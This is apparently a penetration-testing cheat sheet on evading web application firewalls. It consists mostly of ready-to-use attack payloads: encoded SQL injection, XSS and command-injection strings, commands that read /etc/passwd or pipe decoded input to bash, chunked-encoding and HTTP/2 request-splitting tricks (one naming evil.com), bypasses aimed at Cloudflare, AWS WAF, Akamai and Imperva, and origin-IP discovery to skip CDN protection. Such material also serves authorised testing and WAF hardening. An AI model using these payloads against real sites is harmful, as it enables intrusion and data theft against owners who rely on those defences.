# WAF Bypass Techniques

## Summary

Web Application Firewalls (WAFs) inspect HTTP traffic and block requests matching known attack signatures. WAF bypass techniques exploit gaps in parsing, encoding, protocol handling, and architecture to deliver payloads that evade detection while still being processed by the application.

WAFs operate at different layers:
- **Network-level (CDN-based):** Cloudflare, Akamai, AWS WAF, Imperva/Incapsula, Sucuri
- **Host-level:** ModSecurity, NAXSI, IIS Request Filtering
- **Application-level:** Custom middleware, framework-level filters

The fundamental WAF weakness: they must parse input fast and cheaply, while the application parses it thoroughly and permissively.

## Tools

| Tool | Description |
|------|-------------|
| [wafw00f](https://github.com/EnableSecurity/wafw00f) | WAF fingerprinting / detection |
| [bypass-firewalls-by-DNS-history](https://github.com/vincentcox/bypass-firewalls-by-DNS-history) | Find origin IPs behind CDN WAFs |
| [SQLMap tamper scripts](https://github.com/sqlmapproject/sqlmap/tree/master/tamper) | SQL injection WAF bypass encodings |
| [w3af](https://github.com/andresriancho/w3af) | Web app attack/audit framework with WAF evasion |
| [WhatWaf](https://github.com/Ekultek/WhatWaf) | WAF detection and bypass tool |
| Burp Suite Intruder | Fuzz payloads with encoding variations |
| [CloudFlair](https://github.com/christophetd/CloudFlair) | Find origin servers behind Cloudflare |

### WAF Detection

```bash
# Fingerprint the WAF
wafw00f https://target.com

# Verbose fingerprinting
wafw00f https://target.com -v -a

# Check multiple targets
wafw00f -l targets.txt
```

---

## Methodology: WAF Bypass Decision Tree

```
1. Identify the WAF (wafw00f, response headers, error pages)
2. Determine what's blocked (which characters, keywords, patterns)
3. Try encoding bypasses (URL, double, Unicode, HTML entities)
4. Try case variation and keyword alternatives
5. Try comment insertion and whitespace alternatives
6. Try HTTP parameter pollution
7. Try content-type manipulation
8. Try chunked transfer encoding
9. Try HTTP/2 specific techniques
10. Try finding the origin IP to bypass CDN WAF entirely
```

---

## Encoding Bypasses

### URL Encoding

```
# Single URL encoding
' → %27
" → %22
< → %3C
> → %3E
/ → %2F
\ → %5C
( → %28
) → %29
= → %3D
; → %3B
space → %20 or +

# Example: XSS
<script>alert(1)</script>
%3Cscript%3Ealert(1)%3C%2Fscript%3E
```

### Double URL Encoding

The WAF decodes once, the application decodes again:

```
' → %27 → %2527
" → %22 → %2522
< → %3C → %253C
> → %3E → %253E
/ → %2F → %252F

# Example: Path traversal
../../../etc/passwd
%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd

# Example: SQLi
' OR 1=1--
%2527%20OR%201%253D1--
```

### Triple URL Encoding

```
' → %27 → %2527 → %252527
```

### Unicode / UTF-8 Encoding

```
# Unicode normalization bypass
< → ＜ (U+FF1C fullwidth less-than)
> → ＞ (U+FF1E fullwidth greater-than)
' → ＇ (U+FF07 fullwidth apostrophe)
/ → ／ (U+FF0F fullwidth solidus)

# Overlong UTF-8 encoding
< (U+003C):
  Normal: 0x3C
  2-byte overlong: 0xC0 0xBC
  3-byte overlong: 0xE0 0x80 0xBC

# Example
../ → ..%c0%af  (overlong encoding of /)
../ → ..%e0%80%af
```

### HTML Entity Encoding

For XSS payloads in HTML context:

```html
<!-- Decimal entities -->
<img src=x onerror=&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;>

<!-- Hex entities -->
<img src=x onerror=&#x61;&#x6C;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29;>

<!-- Mixed encoding -->
<img src=x onerror=alert(1)>

<!-- Without semicolons (valid in HTML) -->
<img src=x onerror=&#97lert(1)>

<!-- Zero-padded -->
<img src=x onerror=&#0000097;&#0000108;&#0000101;&#0000114;&#0000116;(1)>
```

### Hex Encoding (SQL)

```sql
-- MySQL hex encoding
SELECT 0x61646D696E  -- 'admin'
SELECT UNHEX('61646D696E')

-- PostgreSQL
SELECT E'\x61\x64\x6d\x69\x6e'

-- Example bypass
UNION SELECT username FROM users WHERE username = 0x61646D696E
```

### Octal Encoding

```bash
# Command injection with octal
# cat /etc/passwd
$'\143\141\164' $'\057\145\164\143\057\160\141\163\163\167\144'

# printf-based
$(printf '\143\141\164') $(printf '\057\145\164\143\057\160\141\163\163\167\144')
```

---

## Case Variation

### SQL Keywords

```sql
-- Mixed case
SeLeCt * FrOm users
uNiOn SeLeCt 1,2,3

-- Keywords with inline comments
SEL/**/ECT * FR/**/OM users
UN/**/ION SEL/**/ECT 1,2,3

-- Double keywords (strip-based WAF)
SELSELECTECT * FRFROMOM users
UNUNIONION SELSELECTECT 1,2,3
```

### HTML/XSS

```html
<!-- Tag case variation -->
<ScRiPt>alert(1)</ScRiPt>
<SCRIPT>alert(1)</SCRIPT>
<sCRipt>alert(1)</scRIpt>

<!-- Event handler case -->
<img src=x oNeRrOr=alert(1)>
<svg OnLoAd=alert(1)>
```

---

## Comment Insertion

### SQL Comment Bypass

```sql
-- Inline comments break keyword detection
SEL/**/ECT * FR/**/OM users
UN/**/ION/**/SEL/**/ECT/**/1,2,3

-- MySQL version comments (execute on specific versions)
SELECT /*!50000username*/ FROM users
UNION /*!50000SELECT*/ 1,2,3

-- Nested comments
SEL/*random junk*/ECT
UN/**/ION/**/ALL/**/SEL/**/ECT

-- Multi-line comments
SELECT
/*
bypass
*/
username FROM users
```

### HTML Comment Bypass

```html
<!-- Break tag detection -->
<sc<!---->ript>alert(1)</sc<!---->ript>

<!-- Inside attributes -->
<img src=x onerror="aler&#116;(1)">
```

---

## Whitespace Alternatives

### SQL Whitespace Bypass

```sql
-- Tab instead of space
UNION%09SELECT%091,2,3

-- Newline
UNION%0ASELECT%0A1,2,3

-- Carriage return
UNION%0DSELECT%0D1,2,3

-- Vertical tab
UNION%0BSELECT%0B1,2,3

-- Form feed
UNION%0CSELECT%0C1,2,3

-- MySQL specific: comments as whitespace
UNION/**/SELECT/**/1,2,3

-- MySQL specific: parentheses instead of spaces
UNION(SELECT(1),(2),(3))

-- No space needed with backticks (MySQL)
SELECT`username`FROM`users`
```

### Command Injection Whitespace Bypass

```bash
# $IFS (Internal Field Separator)
cat$IFS/etc/passwd
cat${IFS}/etc/passwd
cat$IFS$9/etc/passwd

# Tab (%09)
cat%09/etc/passwd

# Brace expansion
{cat,/etc/passwd}

# Redirection
cat</etc/passwd

# Newline in URL
cat%0a/etc/passwd

# Using $() with no spaces
$(cat</etc/passwd)
```

---

## HTTP Parameter Pollution (HPP)

Different servers handle duplicate parameters differently:

| Server | Behavior | Example: `?id=1&id=2` |
|--------|----------|----------------------|
| ASP.NET/IIS | Concatenates with comma | `id = "1,2"` |
| PHP/Apache | Takes last | `id = "2"` |
| JSP/Tomcat | Takes first | `id = "1"` |
| Python/Django | Takes last | `id = "2"` |
| Ruby/Rails | Takes last | `id = "2"` |

### HPP WAF Bypass

The WAF inspects one parameter, the application uses another:

```
# WAF checks first occurrence (clean), app uses last (malicious)
?id=1&id=1 UNION SELECT 1,2,3--

# Split payload across parameters (ASP.NET concatenation)
?id=1 UNION/*&id=*/SELECT/*&id=*/1,2,3--
# ASP.NET sees: id = "1 UNION/*,*/SELECT/*,*/1,2,3--"
```

### Parameter Name Pollution

```
# PHP: different parameter parsing
?user[]=admin&user[]=OR 1=1--

# Duplicate with different encoding
?id=1&%69%64=UNION+SELECT+1,2,3--
```

---

## Content-Type Manipulation

### JSON to Form Data

WAF inspects JSON but app accepts both:

```http
# Blocked by WAF (JSON)
POST /api/login
Content-Type: application/json

{"username":"admin' OR 1=1--","password":"x"}

# Bypass: use form encoding instead
POST /api/login
Content-Type: application/x-www-form-urlencoded

username=admin'+OR+1%3D1--&password=x
```

### Multipart Boundary Manipulation

```http
# Non-standard boundary characters
Content-Type: multipart/form-data; boundary=----WAFBypass

# Boundary with whitespace
Content-Type: multipart/form-data; boundary= ----bypass

# Quoted boundary
Content-Type: multipart/form-data; boundary="----bypass"

# Extra parameters
Content-Type: multipart/form-data; boundary=----bypass; charset=utf-8

# Case variation
Content-Type: Multipart/Form-Data; BOUNDARY=----bypass
```

### Charset Manipulation

```http
# UTF-7 encoding
Content-Type: application/x-www-form-urlencoded; charset=utf-7

+ADw-script+AD4-alert(1)+ADw-/script+AD4-

# IBM037 (EBCDIC)
Content-Type: application/x-www-form-urlencoded; charset=ibm037

%A7%95%89%96%95%40%A2%85%93%85%83%A3%40%F1%6B%F2%6B%F3
```

---

## Chunked Transfer Encoding

WAFs may not properly reassemble chunked requests:

```http
POST /search HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded
Transfer-Encoding: chunked

3
q=1
4
 UNI
2
ON
7
 SELECT
3
 1,
1
2
1
,
1
3
1
-
2
-
0

```

### Chunked Extension Bypass

Chunk extensions (after the size, separated by `;`) are ignored by most servers but may confuse WAFs:

```http
Transfer-Encoding: chunked

3;aaaa=bbbb
q=1
4;cccc=dddd
 UNI
2;eeee=ffff
ON
0

```

---

## HTTP/2 Specific Bypasses

### Header Name Case

HTTP/2 requires lowercase headers, but some WAFs don't enforce this in their inspection:

```
# Pseudo-headers with unusual casing in raw frames
:Method: POST  (instead of :method)
```

### CRLF Injection in HTTP/2 Headers

HTTP/2 binary framing doesn't use CRLF, but values containing `\r\n` may survive to HTTP/1.1 downgrade:

```
header-name: value\r\nInjected-Header: malicious
```

### HTTP/2 Request Splitting

```
:path: / HTTP/1.1\r\nHost: evil.com\r\n\r\nGET /admin
```

---

## IP-Based WAF Bypass (Finding Origin IP)

For CDN/cloud WAFs, bypass the WAF entirely by connecting directly to the origin server.

### DNS History

```bash
# SecurityTrails, ViewDNS.info
# Check historical A records for pre-CDN IPs
curl -s "https://securitytrails.com/domain/target.com/history/a" 

# bypass-firewalls-by-DNS-history tool
bash bypass-firewalls-by-DNS-history.sh -d target.com
```

### SSL Certificate Transparency

```bash
# Search Censys/Shodan for the SSL cert
# Certificates with the target's domain in SAN/CN but different IPs
shodan search "ssl.cert.subject.CN:target.com" --fields ip_str

# Censys
censys search "services.tls.certificates.leaf.names: target.com" --index-type hosts
```

### Subdomain Enumeration

```bash
# Non-CDN subdomains may be on the same server
# mail.target.com, ftp.target.com, staging.target.com often point to origin
dig +short mail.target.com
dig +short ftp.target.com
dig +short direct.target.com
dig +short origin.target.com
```

### Email Headers

```bash
# Trigger an email from the application (password reset, signup confirmation)
# Check Received: headers and Return-Path for origin IP
# Example email header:
# Received: from mail.target.com (10.0.1.5) by ...
# Return-Path: <noreply@target.com>
```

### Shodan / Censys Fingerprinting

```bash
# Search for unique response characteristics
shodan search "http.html:'unique string from target.com'" --fields ip_str

# Search by favicon hash
# Calculate mmh3 hash of favicon
python3 -c "
import mmh3, requests, codecs
response = requests.get('https://target.com/favicon.ico')
favicon_hash = mmh3.hash(codecs.lookup('base64').encode(response.content)[0])
print(f'http.favicon.hash:{favicon_hash}')
"
shodan search "http.favicon.hash:HASH_HERE"
```

### Direct Connection Test

```bash
# Once you have a candidate origin IP
curl -s -H "Host: target.com" https://ORIGIN_IP/
curl -s --resolve "target.com:443:ORIGIN_IP" https://target.com/

# Verify it's the same application
diff <(curl -s https://target.com/) <(curl -s -H "Host: target.com" https://ORIGIN_IP/)
```

---

## Cloud WAF Specific Bypasses

### Cloudflare

```bash
# Cloudflare bypass techniques:
# 1. Find origin IP (see above)
# 2. Cloudflare Workers may have different rules than zone rules
# 3. Test API endpoints separately (may have relaxed rules)
# 4. Use different HTTP methods

# Known Cloudflare blocks that can be bypassed:
# SQLi: Use /**/ comments, case mixing, hex encoding
1' /*!50000UnIoN*/ /*!50000SeLeCt*/ 1,2,3-- -

# XSS: Use event handlers not in Cloudflare's signature list
<details open ontoggle=alert(1)>
<svg/onload=alert(1)>
<math><mtext><table><mglyph><style><!--</style><img title="--><img src=x onerror=alert(1)>">

# Path traversal: Double encoding
..%252f..%252f..%252fetc%252fpasswd
```

### AWS WAF

```bash
# AWS WAF bypass techniques:
# 1. Body size limit: AWS WAF inspects first 8KB of body by default
# Pad payload after 8KB of junk data:
padding=AAAA...(8KB)...&payload=<script>alert(1)</script>

# 2. HTTP method override
POST /api/data HTTP/1.1
X-HTTP-Method-Override: PUT

# 3. JSON Unicode escape
{"input": "<script>alert(1)</script>"}

# 4. Multipart form data (less common inspection rules)
Content-Type: multipart/form-data; boundary=bypass
```

### Akamai

```bash
# Akamai bypass techniques:
# 1. Akamai uses learning mode; new patterns may not be in signatures
# 2. Test with uncommon encoding schemes
# 3. HTTP/2 priority manipulation

# SQLi bypass:
' /*!00000union*/ select 1,2,3-- -
' union%23%0aselect 1,2,3-- -
```

### Imperva / Incapsula

```bash
# Imperva bypass techniques:
# 1. Find origin IP (Imperva acts as reverse proxy)
# 2. Use chunked encoding
# 3. Unicode normalization

# XSS bypass:
<Img Src=Xx OnError=alert(1)>
<svg/onload=prompt(1)>

# SQLi bypass:
1' and/*!50000*/1=1-- -
```

---

## Payload Mutation Techniques

### SQL Injection WAF Bypass Payloads

```sql
-- Keyword alternatives
UNION → UNION ALL, /*!50000UNION*/
SELECT → /*!50000SELECT*/, (SELECT)
OR → ||, %7C%7C
AND → &&, %26%26
INFORMATION_SCHEMA → information_schema, `information_schema`

-- Function alternatives  
CONCAT() → CONCAT_WS(), GROUP_CONCAT()
SUBSTR() → SUBSTRING(), MID(), LEFT(), RIGHT()
ASCII() → ORD(), HEX()
SLEEP() → BENCHMARK(10000000,SHA1('test'))
CHAR() → CHR() (Oracle/Postgres), 0x hex

-- Full bypass payloads
-1'/*!50000UnIoN*/+/*!50000SeLeCt*/+1,2,3--+-
-1'/**/UNION/**/ALL/**/SELECT/**/1,2,3--+-
1' AND 1=1 ORDER BY 1--+- → 1'%0aAND%0a1=1%0aORDER%0aBY%0a1--%0a+-

-- Stacked queries via hex
SET @q=0x53454C454354202A2046524F4D207573657273;PREPARE stmt FROM @q;EXECUTE stmt;

-- Time-based with alternatives
1' AND (SELECT * FROM (SELECT(SLEEP(5)))x)--+-
1' AND BENCHMARK(10000000,SHA1('bypass'))--+-
```

### XSS WAF Bypass Payloads

```html
<!-- Unusual tags -->
<details open ontoggle=alert(1)>
<marquee onstart=alert(1)>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>
<body onload=alert(1)>
<input onfocus=alert(1) autofocus>
<select onfocus=alert(1) autofocus>
<textarea onfocus=alert(1) autofocus>
<keygen onfocus=alert(1) autofocus>
<meter onmouseover=alert(1)>0</meter>

<!-- JavaScript protocol -->
<a href=javascript:alert(1)>click</a>
<a href=javascript:alert&lpar;1&rpar;>click</a>
<a href="javascript:void(0)" onclick=alert(1)>click</a>

<!-- Template literals -->
<script>alert`1`</script>
<img src=x onerror=alert`1`>

<!-- Constructor-based -->
<img src=x onerror="[].constructor.constructor('alert(1)')()">
<img src=x onerror="window['al'+'ert'](1)">

<!-- SVG-based -->
<svg><script>alert(1)</script></svg>
<svg/onload=alert(1)>
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
<svg><set onbegin=alert(1) attributename=x to=1>

<!-- Encoding in event handlers -->
<img src=x onerror=alert(1)>
<img src=x onerror=eval(atob('YWxlcnQoMSk='))>
<img src=x onerror=eval(String.fromCharCode(97,108,101,114,116,40,49,41))>

<!-- Mutation XSS (mXSS) -->
<math><mtext><table><mglyph><style><!--</style><img title="--><img src=x onerror=alert(1)>">
<svg><![CDATA[><image xlink:href="]]><img/src=xx:x onerror=alert(1)//">
```

### Command Injection WAF Bypass Payloads

```bash
# Quote insertion to break keyword matching
c'a't /etc/passwd
c"a"t /etc/passwd
c\at /etc/passwd

# Variable expansion
/???/??t /???/p??s??  → /bin/cat /etc/passwd
/???/b??/w?o?m?       → /usr/bin/whoami

# Wildcard globbing
cat /etc/pass*
cat /etc/pas?wd

# Base64 execution
echo Y2F0IC9ldGMvcGFzc3dk | base64 -d | bash
bash -c '{echo,Y2F0IC9ldGMvcGFzc3dk}|{base64,-d}|bash'

# $() and backtick alternatives
`cat /etc/passwd`
$(cat /etc/passwd)

# Hex execution
echo -e '\x63\x61\x74\x20\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64' | bash

# xxd pipe
echo 636174202f6574632f706173737764 | xxd -r -p | bash
```

---

## SQLMap Tamper Scripts

SQLMap includes tamper scripts specifically for WAF bypass:

```bash
# Common tamper scripts
sqlmap -u "http://target.com/page?id=1" --tamper=space2comment
sqlmap -u "http://target.com/page?id=1" --tamper=between
sqlmap -u "http://target.com/page?id=1" --tamper=randomcase
sqlmap -u "http://target.com/page?id=1" --tamper=charencode
sqlmap -u "http://target.com/page?id=1" --tamper=charunicodeencode
sqlmap -u "http://target.com/page?id=1" --tamper=equaltolike
sqlmap -u "http://target.com/page?id=1" --tamper=percentage

# Chain multiple tamper scripts
sqlmap -u "http://target.com/page?id=1" \
    --tamper=space2comment,randomcase,between,charencode

# Common combinations for specific WAFs
# Cloudflare:
sqlmap --tamper=space2comment,charencode,randomcase
# ModSecurity:
sqlmap --tamper=modsecurityversioned,space2comment
# AWS WAF:
sqlmap --tamper=charunicodeencode,space2comment,between
```

---

## References

- [PortSwigger - WAF Bypass](https://portswigger.net/web-security/essential-skills/obfuscating-attacks-using-encodings)
- [PayloadsAllTheThings - WAF Bypass](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/WAF%20Bypass)
- [HackTricks - WAF Bypass](https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/waf-bypass)
- [OWASP - WAF](https://owasp.org/www-community/Web_Application_Firewall)
- [SQLMap Tamper Scripts](https://github.com/sqlmapproject/sqlmap/tree/master/tamper)
- [Cloudflare WAF Bypass Research](https://github.com/0xInfection/Awesome-WAF)
- [Awesome-WAF - WAF Bypass Collection](https://github.com/0xInfection/Awesome-WAF)
